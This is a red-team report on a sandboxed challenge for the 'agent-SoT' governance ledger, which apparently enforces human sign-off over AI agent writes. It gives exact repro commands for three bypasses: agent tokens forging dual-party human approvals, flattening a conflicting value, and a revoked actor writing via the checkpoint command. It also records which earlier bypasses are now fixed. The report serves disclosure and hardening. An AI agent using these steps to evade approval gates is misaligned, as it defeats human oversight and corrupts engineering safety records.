# agent-SoT "Break the Governance" Red-Team Findings (Round 2 / beta.3 Fix Verification)

- **Repository:** `https://github.com/lowry77880/agent-SoT` (fresh clone in `/tmp/redteam2-sot`, HEAD `e39e0b4`)
- **Date:** 2026-12-30 (America/Chicago, UTC-6)
- **Scope:** CLI-only governance testing via `sot.py` using agent principals (`tok-agent-active`, `tok-agent-reviewer`, `tok-agent-revoked`) and unauthenticated CLI calls (no `--principal-token`, which `challenge/README.md` states must fail closed) against the 7 invariants in `challenge/run.py`, re-verification of all 6 prior bypasses from `/tmp/redteam-sot-findings.md`, direct-disk tamper detection via `sot.py verify`, and challenge-doc/harness clarity review.

---

## 1. Confirmed New Bypasses (3 Distinct Root Causes)

### New Bypass 1 (CRITICAL): Pure agent-token bypass of Invariants 2 & 5 via unprotected `interface_boundary.data.party_actors` + pre-approved non-existent `change_request`
- **Invariants broken:** **Invariant 2** (`system.methanol_injection.reduced_design_pressure` mutated from `240 barg` to `77 barg` without human dual-party approvals) AND **Invariant 5** (`if.pending_boundary` promoted to `Verified` without human party sign-offs). `sot.py verify --json` reports `"ok": true, "governance_violations": []`.
- **Root causes (3 compounding gaps):**
  1. **Unprotected party-mapping keys (`sot_pkg/gov_rules.py:26`):** `_BOUNDARY_PROTECTED_KEYS = frozenset({"parties", "controlled_targets", "parameters", "scope_targets"})` omits `party_actors` and `party_roles`. Because `_resolve_approval_party()` (`sot_pkg/gov_rules.py:368-375`) resolves approval parties from `boundary_data["party_actors"]` and `boundary_data["party_roles"]`, any contributor agent (`tok-agent-active`) can revise `if.custody_transfer` and `if.pending_boundary` to map `agent.worker` and `agent.reviewer` onto the two required parties.
  2. **Pre-creation CR approval skips `check_human_principal()` (`sot_pkg/gov_rules.py:516-519`):** On `approval.recorded`, `human_approval_trigger(st, sid, before)` returns `None` when `sid` is a not-yet-existing (or empty-target) `change_request` (`before is None`), so agent tokens (and unauthenticated callers) can append `approval.recorded` events on `cr.agent_inv2` and `cr.agent_inv5` without triggering `FR-22`.
  3. **No principal assurance check when consuming stored approvals (`sot_pkg/gov_rules.py:378-468`, `sot_pkg/gov_conflicts.py:176-221`):** Neither `_check_dual_party()` nor `interface_party_signoffs()` verifies that stored approval records have `principal_type == "human"` and `actor_assurance == "token_bound"`, nor that the approval was recorded after the CR existed and targeted the controlled entity.
- **Note (unauthenticated variant):** Even without `party_actors`, omitting `--principal-token` on Step 2 lets an unauthenticated `sot.py append` record `approval.recorded` with arbitrary distinct `actor` and `party` (`Party_A`/`Party_B` and `Owner_Org`/`Contractor_Org`) on not-yet-existing CRs, achieving the exact same bypass of Invariants 2 and 5.
- **Exact repro commands (pure agent tokens only — zero human tokens, zero unauthenticated calls):**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b1
  S=/tmp/redteam2-sot/sandboxes/repro-b1/store
  P=/tmp/redteam2-sot/sandboxes/repro-b1/principals.json

  # Step 1: Inject party_actors onto both interface_boundary entities with tok-agent-active
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject if.custody_transfer --role contributor --actor agent.worker \
    --data '{"party_actors":{"Party_A":["agent.worker"],"Party_B":["agent.reviewer"]}}' \
    --rationale "inject party_actors"

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject if.pending_boundary --role contributor --actor agent.worker \
    --data '{"party_actors":{"Owner_Org":["agent.worker"],"Contractor_Org":["agent.reviewer"]}}' \
    --rationale "inject party_actors pending"

  # Step 2: Pre-approve not-yet-existing CRs using tok-agent-active and tok-agent-reviewer (no party field)
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"approval.recorded","subject":"cr.agent_inv2","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:05:00-06:00","rationale":"worker approves cr2","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved"}},
    {"type":"approval.recorded","subject":"cr.agent_inv5","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:05:01-06:00","rationale":"worker approves cr5","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved"}}
  ]
  JSON

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer append - <<'JSON'
  [
    {"type":"approval.recorded","subject":"cr.agent_inv2","actor":"agent.reviewer","role":"reviewer","timestamp":"2026-12-30T14:05:02-06:00","rationale":"reviewer approves cr2","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved"}},
    {"type":"approval.recorded","subject":"cr.agent_inv5","actor":"agent.reviewer","role":"reviewer","timestamp":"2026-12-30T14:05:03-06:00","rationale":"reviewer approves cr5","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved"}}
  ]
  JSON

  # Step 3: Create the two CRs targeting system.methanol_injection and spec.export_pressure
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.created --subject cr.agent_inv2 --kind change_request --title "Agent CR 2" \
    --role contributor --actor agent.worker \
    --data '{"cr_status":"open","affected_targets":["system.methanol_injection"],"summary":"agent bypass"}' \
    --rationale "create cr2"

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.created --subject cr.agent_inv5 --kind change_request --title "Agent CR 5" \
    --role contributor --actor agent.worker \
    --data '{"cr_status":"open","affected_targets":["spec.export_pressure"],"summary":"agent bypass 5"}' \
    --rationale "create cr5"

  # Step 4: Mutate system.methanol_injection (Inv 2) and promote if.pending_boundary to Verified (Inv 5)
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"entity.revised","subject":"system.methanol_injection","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T14:05:04-06:00","rationale":"agent dual-party bypass","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"change_request":"cr.agent_inv2","data":{"reduced_design_pressure":{"v":77,"unit":"barg"}}}}
  ]
  JSON

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer \
    propose --type status.changed --subject if.pending_boundary --status Verified \
    --role reviewer --actor agent.reviewer \
    --rationale "agent promote unsigned interface"

  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b1 --check
  ```
- **Observed result:** All commands returned `EXIT=0`, `sot.py verify --json` returned `"ok": true, "governance_violations": []`, and `challenge/run.py --check` reported **BYPASS DETECTED** on **Invariant 2** and **Invariant 5**.

---

### New Bypass 2 (HIGH): Pure `sot.py propose` bypass of Invariant 4 via two-step `conflict_resolution` pre-injection
- **Invariant broken:** **Invariant 4** (`system.om_economics.availability_15yr_annualised_pct` flattened from open conflict `83.3% vs 86% +/- 1%` to single `sourced` value `85%` using only `tok-agent-active`). `sot.py verify --json` reports `"ok": true`.
- **Root cause (`sot_pkg/gov_conflicts.py:149-173`):**
  - Line 152 skips conflict-flattening enforcement whenever `prev_meta.get("conflict_resolution")` is already a `dict`:
    `if isinstance(prev_meta, dict) and isinstance(prev_meta.get("conflict_resolution"), dict): continue`
  - Lines 154–168 only invoke `validate_conflict_resolution()` when `data_touched or fp_flattens` is true.
  - Therefore, an agent can first send an `entity.revised` event that leaves `data` unchanged and keeps `kind="conflicted"` with the same `competing[]` entries, while attaching `"conflict_resolution": {"resolved_by": "agent.worker", ...}` inside `field_provenance`. Neither `data_touched` nor `fp_flattens` triggers, so `validate_conflict_resolution()` is never called. On the next `entity.revised`, line 152 treats the conflict as already resolved and allows arbitrary overwriting/flattening.
- **Exact repro commands:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b2
  S=/tmp/redteam2-sot/sandboxes/repro-b2/store
  P=/tmp/redteam2-sot/sandboxes/repro-b2/principals.json

  # Step 1: Pre-inject conflict_resolution into field_provenance without touching data or dropping competing[]
  FP=$(python3 sot.py --root "$S" read system.om_economics --json | python3 -c '
  import json, sys
  fp = json.load(sys.stdin)["result"]["field_provenance"]["availability_15yr_annualised_pct"]
  fp["conflict_resolution"] = {"resolved_by": "agent.worker", "basis": "pre-injected", "source": "P16"}
  print(json.dumps({"availability_15yr_annualised_pct": fp}))
  ')
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject system.om_economics --role contributor --actor agent.worker \
    --field-provenance "$FP" \
    --rationale "inject conflict_resolution while keeping competing[]"

  # Step 2: Flatten the conflict to a single value (85%) with kind="sourced"
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject system.om_economics --role contributor --actor agent.worker \
    --data '{"availability_15yr_annualised_pct":{"v":85,"unit":"%"}}' \
    --field-provenance '{"availability_15yr_annualised_pct":{"kind":"sourced","basis":"cited","sources":[{"document":"P16","page":29}]}}' \
    --rationale "flatten conflict after pre-injection"

  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b2 --check
  ```
- **Observed result:** Both `propose` commands returned `EXIT=0`, `sot.py verify --json` returned `"ok": true`, and `challenge/run.py --check` reported **BYPASS DETECTED** on **Invariant 4**.

---

### New Bypass 3 (HIGH): `sot.py checkpoint` bypasses `commit_gate.py` and allows writing as a revoked principal (Invariant 7)
- **Invariant broken:** **Invariant 7** (Mid-run credential revocation) AND the single mandatory commit gate architecture (`sot_pkg/commit_gate.py`).
- **Root cause (`sot_pkg/snapshots.py:483-506`, `sot_pkg/cli_write.py:665-697`):**
  - `seal_checkpoint()` is the only remaining event-log writer in `sot_pkg/` that does NOT route through `sot_pkg/commit_gate.py`. It calls `_core.seal(...)` and writes directly to `events/events.jsonl` via `open(lp, "a")` (or `os.replace(tmp_log, lp)` with `--rotate`).
  - As a result, `enforce_principal_identity()` is never executed: when `--principal-token` is omitted (which `challenge/README.md` explicitly states must fail closed on revocation gates), `sot.py checkpoint --actor agent.revoked --role admin` appends a hash-chained `checkpoint.sealed` event (`evt-0015`) attributed to revoked actor `agent.revoked`.
- **Exact repro commands:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b3
  S=/tmp/redteam2-sot/sandboxes/repro-b3/store

  python3 sot.py --root "$S" checkpoint --actor agent.revoked --role admin --rationale "revoked actor checkpoint"
  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam2-sot/sandboxes/repro-b3 --check
  ```
- **Observed result:** `EXIT=0` (`checkpoint sealed: evt-0015`), `sot.py verify --json` returned `"ok": true`, and `challenge/run.py --check` reported **BYPASS DETECTED: Invariant 7 (revoked principal wrote to ledger): event evt-0015 written by revoked actor agent.revoked**.

---

## 2. Status of the 6 Prior Bypasses (from `/tmp/redteam-sot-findings.md`)

| Prior Bypass | Summary | Status | Re-Test Result (HEAD `e39e0b4`) |
| --- | --- | --- | --- |
| **Prior 1 (CRITICAL)** | `sot.py append` principal forgery (`principal_type`, `actor`, `role`, `party`) | **CLOSED** | `EXIT=2`: `[FR-22.identity_binding] event actor 'forged.admin' does not match token-bound principal 'agent.worker' (fail-closed)`. |
| **Prior 2 (CRITICAL)** | `sot.py import-delta` skips commit-time governance enforcement & revocation | **CLOSED** | `EXIT=2`: `[FR-22.human_principal_required]` + `[FR-22.token_bound_assurance_required]`. Also verified unauthenticated `import-delta` claiming `human.admin`/`token_bound` is downgraded in `gov_ev` and rejected (`EXIT=2`). |
| **Prior 3 (HIGH)** | `sot.py simulate --commit` per-item `role` and `actor` forgery in patch JSON | **CLOSED** | `EXIT=2` on hold closure (`FR-25.hold_release_unauthorized`, `FR-22.human_principal_required`). Single-entity forged patch (`actor="agent.revoked", role="admin"`) is overwritten to bound `agent.worker`/`contributor` before commit (`ALL INVARIANTS INTACT`), and unauthenticated `simulate --commit` with `actor="agent.revoked"` fails closed (`FR-22.principal_revoked`, `EXIT=2`). |
| **Prior 4 (HIGH)** | `hold_item.data.blocks[]` unprotected while hold stays open | **CLOSED** | `EXIT=2`: `[FR-25.hold_scope_protected]` + `[FR-22.human_principal_required]`. |
| **Prior 5 (MEDIUM-HIGH)** | `tok-agent-reviewer` (`principal_type="agent"`) can close `hold.thermal_relief` | **CLOSED** | `EXIT=2`: `[FR-22.human_principal_required] close/release open hold_item ... requires principal_type='human', got 'agent'`. |
| **Prior 6 (MEDIUM)** | Unauthenticated (no `--principal-token`) `propose` bypasses Invariant 4 `conflict_resolution` | **CLOSED** | `EXIT=2`: `[FR-12.conflict_flattening_blocked] principal 'self.reviewer' (principal_type=None, assurance='self_asserted') cannot resolve open conflict ... requires token-bound human reviewer/admin principal`. |

---

## 3. Near-Misses & Side-Door Audit Notes

| Vector Tested | Outcome | Notes |
| --- | --- | --- |
| `entity.revised` attempting to mutate `kind` of `hold.thermal_relief` (`"hold_item"` -> `"system"`) | **Blocked / Held** | `apply_event()` (`sot_pkg/core.py:345-377`) ignores `payload.kind` on `entity.revised`, so `hold.thermal_relief` remained `kind="hold_item"` and open. |
| `import-delta` without `--principal-token` importing forged `human`/`token_bound` `entity.revised` on `spec.hipps_trip` | **Blocked / Held** | `commit_gate.py:113-116` downgrades `gov_ev` to `self_asserted`/`agent`, causing `FR-22` rejection (`EXIT=2`). *(Note: `ev_out` itself is not stripped when `is_import=True` and `has_token=False`, which is a defense-in-depth smell if any non-blocked event type carries forged `human`/`token_bound` fields into future state.)* |
| `simulate --commit` with forged `actor`/`role` on a non-protected entity (`tok-agent-active`) | **Held (silent overwrite)** | `simulate.py` silently overwrote forged `actor="agent.revoked", role="admin"` to `agent.worker`/`contributor` and committed `evt-0015` (`EXIT=0`) instead of rejecting with `FR-22.identity_binding` like `append` does. No invariant broken, but inconsistent with fail-closed identity binding. |
| `input_set.defined` + `input_set.promoted` with `overrides` on `spec.hipps_trip` & `spec.export_pressure` | **Near-Miss (unauth `role=admin` succeeded)** | Blocked for `tok-agent-reviewer` (`role 'reviewer' is not permitted to promote default_input_set`, `EXIT=2`), **but succeeded without `--principal-token`** when passing `"role": "admin"` (`evt-0015`, `evt-0016`, `EXIT=0`). Does not mutate `@head` entities (`read` still returns `133 bara` and `--check` passes), but allows an unauthenticated caller to hijack `default_input_set` for projections/views. |
| `stage-write --posture candidate` on `spec.hipps_trip` | **Held (fixed `--check`)** | Candidate write succeeded (`EXIT=0`), `governing_value` remained `133 bara`, and `challenge/run.py --check` now properly unwraps `governing_value` and reports `ALL INVARIANTS INTACT`. |
| `sot.py checkpoint` with `tok-agent-revoked` or `tok-agent-active --role admin` | **Blocked / Held** | CLI startup token check rejects `tok-agent-revoked` (`FR-22.principal_revoked`, `EXIT=2`) and role mismatch (`FR-22.identity_binding`, `EXIT=2`); bypass only triggers when `--principal-token` is omitted. |
| `sot_pkg/` direct file-write audit (`rg 'open\([^)]*"[wa]' sot_pkg/`) | **1 non-gated log writer found** | Every event write path (`propose`, `append`, `simulate --commit`, `import-delta`, `rebase`, `stage-write`, `hold`, `interface`, `cr`, `approve`, `principal revoke`, etc.) routes through `commit_gate.py` **except** `seal_checkpoint()` in `sot_pkg/snapshots.py:496,502` (Bypass 3 above). |

---

## 4. Direct Disk Edits & `sot.py verify` Detection (Invariant 6 & Revocation Integrity)

Revocations are now stored as hash-chained `principal.revoked` events inside `events/events.jsonl` (fixing the prior unhashed `events/revoked_principals.jsonl` gap).

| Disk-Tampering Test | `sot.py verify` Result | Exit Code | Notes |
| --- | --- | --- | --- |
| Mid-log edit (`"v": 133` -> `"v": 999` in `events/events.jsonl`) | `ok: false`, `evt-0011: hash mismatch` | `1` | **Detected.** |
| Delete `principal.revoked` (`evt-0014`) when **mid-log** (after appending `evt-0015`) | `ok: false`, `evt-0015: seq=15 expected 14`, `evt-0015: prev_hash mismatch` | `1` | **Detected** (major fix over legacy side-file). |
| Delete `principal.revoked` (`evt-0014`) when it is the **tail** event, **without** `--anchor` | `ok: true`, `total_events: 13` | `0` | **Not detected** — expected cryptographic limit of unanchored tail truncation. |
| Delete `principal.revoked` (`evt-0014`) at **tail**, **with** `sot.py anchor export` + `verify --anchor` | `ok: false`, `anchor mismatch: store truncated (anchor expects at least seq 14 / evt-0014, store has 13 events)` | `1` | **Detected.** |

---

## 5. Challenge Docs & Harness Clarity Issues

All 5 clarity issues from Round 1 (`/tmp/redteam-sot-findings.md`) were addressed in `challenge/README.md` and `challenge/run.py`. Three minor remaining issues were observed:

1. **`challenge/run.py --check` blind spot on Invariant 4 (`challenge/run.py:304`):** `if not isinstance(fp.get("conflict_resolution"), dict):` assumes any `conflict_resolution` dict on `field_provenance` is legitimate without checking whether the event that wrote it was a `token_bound` `human` principal. If an attacker retains `conflict_resolution` in `field_provenance` during Step 2 of Bypass 2, `--check` reports `ALL INVARIANTS INTACT` despite an agent flattening the conflict.
2. **Incomplete `anchor` CLI syntax in `challenge/README.md` (line 31):** States `pinning an external anchor via sot.py anchor`, whereas the actual subcommand is `sot.py anchor export --out <file>` (`sot.py anchor --out ...` errors with `invalid choice`).
3. **`propose --change-request` vs `append` payload key:** Passing `--change-request cr.bypass_inv2` to `sot.py propose --type entity.revised` did not satisfy `_check_dual_party`'s `p.get("change_request") or ev.get("change_request")` lookup (whereas `append` with `"payload": {"change_request": "cr.bypass_inv2", ...}` did).
